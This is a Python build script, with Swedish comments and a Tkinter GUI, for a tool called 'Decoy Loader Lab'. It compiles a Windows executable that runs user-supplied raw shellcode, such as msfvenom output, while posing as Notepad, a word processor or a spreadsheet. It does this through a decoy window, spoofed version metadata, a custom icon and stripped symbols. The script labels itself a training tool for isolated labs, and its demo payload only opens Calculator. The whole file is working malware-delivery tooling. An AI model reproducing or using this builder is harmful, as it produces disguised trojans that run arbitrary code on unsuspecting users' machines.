#!/usr/bin/env python3
"""Decoy Loader Lab – bygger en loader som visar ett valt programfönster.

Utbildningsverktyg för isolerad labbmiljö. Läs README.md före användning.

    python build_loader.py                                  # fönster att välja i
    python build_loader.py --skin sheet --out dist/Kalkylark.exe
"""

from __future__ import annotations

import argparse
import re
import shutil
import subprocess
import sys
import tempfile
import threading
from pathlib import Path

__version__ = "0.1.0"

ROOT = Path(__file__).resolve().parent
SRC = ROOT / "src"
DEMO_PAYLOAD = SRC / "payload_demo.h"

# Verktygets skal: vilka program fönstret kan se ut som.
SKINS = {
    "notes": {
        "label": "Anteckningar",
        "description": "Anteckningar",
        "define": "DECOY_SKIN_NOTES",
    },
    "document": {
        "label": "Textredigerare (Office-liknande)",
        "description": "Textredigerare",
        "define": "DECOY_SKIN_DOCUMENT",
    },
    "sheet": {
        "label": "Kalkylark (Office-liknande)",
        "description": "Kalkylark",
        "define": "DECOY_SKIN_SHEET",
    },
}
DEFAULT_NAMES = {"notes": "Anteckningar.exe", "document": "Textredigerare.exe", "sheet": "Kalkylark.exe"}

NAME_PATTERN = re.compile(r"^[A-Za-z0-9][A-Za-z0-9 _-]{0,39}$")
RESERVED_NAMES = {"con", "prn", "aux", "nul", "com1", "com2", "com3", "com4", "com5",
                  "com6", "com7", "com8", "com9", "lpt1", "lpt2", "lpt3", "lpt4", "lpt5",
                  "lpt6", "lpt7", "lpt8", "lpt9"}


class BuildError(Exception):
    """Ett fel som användaren kan rätta till. Meddelandet visas i gränssnittet."""


def compilers() -> tuple[str, str] | None:
    """Söker MinGW-w64 x64. Returnerar (gcc, windres) eller None."""
    for gcc, windres in (("x86_64-w64-mingw32-gcc", "x86_64-w64-mingw32-windres"), ("gcc", "windres")):
        found = shutil.which(gcc), shutil.which(windres)
        if all(found):
            return found
    return None


def write_payload_header(data: bytes, target: Path) -> None:
    """Skriver råa bytes som en C-array, samma format som msfvenom -f c."""
    lines = ["unsigned char payload[] ="]
    for start in range(0, len(data), 16):
        chunk = data[start:start + 16]
        lines.append("\"" + "".join(f"\\x{byte:02x}" for byte in chunk) + "\"")
    target.write_text("\n".join(lines) + ";\n", encoding="ascii")


def resource_text(skin: str, exe_name: str, icon: bool) -> str:
    """Versioninformationen som syns i filens egenskaper i Utforskaren."""
    description = SKINS[skin]["description"]
    icon_line = '1 ICON "app.ico"' if icon else ""
    numbers = ",".join((__version__ + ".0.0").split(".")[:4])
    return f"""#include <windows.h>
{icon_line}
1 VERSIONINFO
FILEVERSION {numbers}
PRODUCTVERSION {numbers}
FILEOS VOS_NT_WINDOWS32
FILETYPE VFT_APP
BEGIN
  BLOCK "StringFileInfo"
  BEGIN
    BLOCK "040904B0"
    BEGIN
      VALUE "FileDescription", "{description}"
      VALUE "ProductName", "{description}"
      VALUE "FileVersion", "{__version__}"
      VALUE "ProductVersion", "{__version__}"
      VALUE "OriginalFilename", "{exe_name}"
      VALUE "InternalName", "{Path(exe_name).stem}"
    END
  END
  BLOCK "VarFileInfo"
  BEGIN
    VALUE "Translation", 0x409, 1200
  END
END
"""


def _run(command: list[str], folder: Path) -> None:
    result = subprocess.run(command, cwd=folder, capture_output=True, text=True,
                            encoding="utf-8", errors="replace", check=False)
    if result.returncode != 0:
        detail = (result.stderr or result.stdout).strip()[-1500:]
        raise BuildError(f"Kompileringen misslyckades:\n{detail}")


def build(skin: str, output: Path, payload: Path | None = None, icon: Path | None = None) -> Path:
    """Bygger exe-filen och returnerar sökvägen till den."""
    if skin not in SKINS:
        raise BuildError(f"Okänt skal: {skin}. Välj bland: {', '.join(SKINS)}.")
    stem = output.stem
    if output.suffix.lower() != ".exe" or not NAME_PATTERN.fullmatch(stem) or stem.lower() in RESERVED_NAMES:
        raise BuildError("Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, "
                         "mellanslag, - och _. Det får inte vara ett reserverat namn som CON eller NUL.")

    tools = compilers()
    if tools is None:
        raise BuildError("Hittar inte MinGW-w64 (gcc och windres). "
                         "Linux (Debian, Ubuntu, Kali): sudo apt install gcc-mingw-w64-x86-64. "
                         "Windows: installera w64devkit eller MSYS2 och lägg dess bin-mapp i PATH.")
    gcc, windres = tools

    for label, source in (("Lastfilen", payload), ("Ikonfilen", icon)):
        if source is not None and not source.is_file():
            raise BuildError(f"{label} finns inte: {source}")
    if payload is not None and payload.stat().st_size == 0:
        raise BuildError("Lastfilen är tom.")

    output.parent.mkdir(parents=True, exist_ok=True)
    with tempfile.TemporaryDirectory(prefix="decoy-loader-") as work:
        work = Path(work)
        if payload is None:
            shutil.copyfile(DEMO_PAYLOAD, work / "payload.h")
        else:
            write_payload_header(payload.read_bytes(), work / "payload.h")
        if icon is not None:
            shutil.copyfile(icon, work / "app.ico")
        (work / "resource.rc").write_text(resource_text(skin, output.name, icon is not None), encoding="utf-8")

        _run([windres, "--codepage", "65001", "-O", "coff", "resource.rc", "resource.o"], work)
        _run([gcc, "-O2", "-Wall", "-Wextra", "-s", "-mwindows", f"-D{SKINS[skin]['define']}",
              "-I", str(work), "-I", str(SRC), str(SRC / "decoy_loader.c"), "resource.o",
              "-o", str(output.resolve()), "-lcomctl32", "-lgdi32"], work)
    return output


def gui() -> None:
    """Ett enkelt fönster där man väljer skal, namn och last, och bygger."""
    import tkinter as tk
    from tkinter import filedialog, messagebox, ttk

    label_to_skin = {info["label"]: key for key, info in SKINS.items()}
    window = tk.Tk()
    window.title(f"Decoy Loader Lab {__version__}")
    window.resizable(False, False)

    skin_label = tk.StringVar(value=SKINS["notes"]["label"])
    name = tk.StringVar(value=DEFAULT_NAMES["notes"])
    payload = tk.StringVar()
    payload_label = tk.StringVar(value="Demolast (öppnar Kalkylatorn)")
    icon = tk.StringVar()
    status = tk.StringVar(value="Endast för isolerad labbmiljö.")

    frame = ttk.Frame(window, padding=12)
    frame.grid()
    frame.columnconfigure(1, weight=1)

    def on_skin_change(event: object) -> None:
        key = label_to_skin[skin_label.get()]
        if name.get() in DEFAULT_NAMES.values():
            name.set(DEFAULT_NAMES[key])

    ttk.Label(frame, text="Programtyp (skalet)").grid(row=0, column=0, sticky="w", pady=3)
    ttk.Combobox(frame, textvariable=skin_label, values=list(label_to_skin), state="readonly",
                 width=28).grid(row=0, column=1, sticky="w", pady=3)
    frame.bind("<<ComboboxSelected>>", on_skin_change)

    ttk.Label(frame, text="Filnamn").grid(row=1, column=0, sticky="w", pady=3)
    ttk.Entry(frame, textvariable=name, width=30).grid(row=1, column=1, sticky="w", pady=3)

    def choose_payload() -> None:
        chosen = filedialog.askopenfilename(title="Välj lastfil",
                                            filetypes=[("Rå shellcode", "*.bin"), ("Alla filer", "*")])
        if chosen:
            payload.set(chosen)
            payload_label.set(Path(chosen).name)

    def choose_icon() -> None:
        chosen = filedialog.askopenfilename(title="Välj ikon", filetypes=[("Ikon", "*.ico")])
        if chosen:
            icon.set(chosen)

    ttk.Label(frame, text="Last").grid(row=2, column=0, sticky="w", pady=3)
    ttk.Label(frame, textvariable=payload_label).grid(row=2, column=1, sticky="w", pady=3)
    ttk.Button(frame, text="Välj .bin-fil…", command=choose_payload).grid(row=2, column=2, padx=6, pady=3)
    ttk.Label(frame, text="Ikon (valfritt)").grid(row=3, column=0, sticky="w", pady=3)
    ttk.Label(frame, textvariable=icon).grid(row=3, column=1, sticky="w", pady=3)
    ttk.Button(frame, text="Välj .ico-fil…", command=choose_icon).grid(row=3, column=2, padx=6, pady=3)

    def failed(message: str) -> None:
        build_button.state(["!disabled"])
        status.set("Det gick inte att bygga.")
        messagebox.showerror("Det gick inte att bygga", message)

    def finished(result: Path) -> None:
        build_button.state(["!disabled"])
        status.set(f"Klar: {result}")

    def start_build() -> None:
        target = filedialog.asksaveasfilename(title="Spara programmet som", defaultextension=".exe",
                                              initialfile=name.get(), initialdir=str(ROOT))
        if not target:
            return
        chosen = (label_to_skin[skin_label.get()], Path(target),
                  Path(payload.get()) if payload.get() else None,
                  Path(icon.get()) if icon.get() else None)
        build_button.state(["disabled"])
        status.set("Bygger…")

        def work() -> None:
            try:
                result = build(*chosen)
            except BuildError as error:
                window.after(0, failed, str(error))
            else:
                window.after(0, finished, result)

        threading.Thread(target=work, daemon=True).start()

    build_button = ttk.Button(frame, text="Bygg…", command=start_build)
    build_button.grid(row=4, column=0, columnspan=3, sticky="ew", pady=(10, 6))
    ttk.Label(frame, textvariable=status, wraplength=380).grid(row=5, column=0, columnspan=3, sticky="w")

    window.mainloop()


def main(argv: list[str] | None = None) -> int:
    arguments = list(sys.argv[1:]) if argv is None else argv
    if not arguments:
        try:
            gui()
        except Exception as error:  # tkinter saknas eller ingen skärm
            print(f"Fel: fönstret kunde inte öppnas ({error}). "
                  f"Använd kommandoraden, till exempel: python build_loader.py --skin notes --help",
                  file=sys.stderr)
            return 2
        return 0

    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--skin", choices=list(SKINS), default="notes",
                        help="vilket program lasten ska se ut som (standard: notes)")
    parser.add_argument("--out", help="sökväg till exe-filen (standard: programmets namn i aktuell mapp)")
    parser.add_argument("--payload", help="rå shellcode i en .bin-fil. Utan detta används demolasten")
    parser.add_argument("--icon", help=".ico-fil som programmets ikon")
    parser.add_argument("--version", action="version", version=f"%(prog)s {__version__}")
    args = parser.parse_args(arguments)

    try:
        output = Path(args.out or DEFAULT_NAMES[args.skin])
        build(args.skin, output, Path(args.payload) if args.payload else None,
              Path(args.icon) if args.icon else None)
    except BuildError as error:
        print(f"Fel: {error}", file=sys.stderr)
        return 2
    print(f"Klar: {output}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
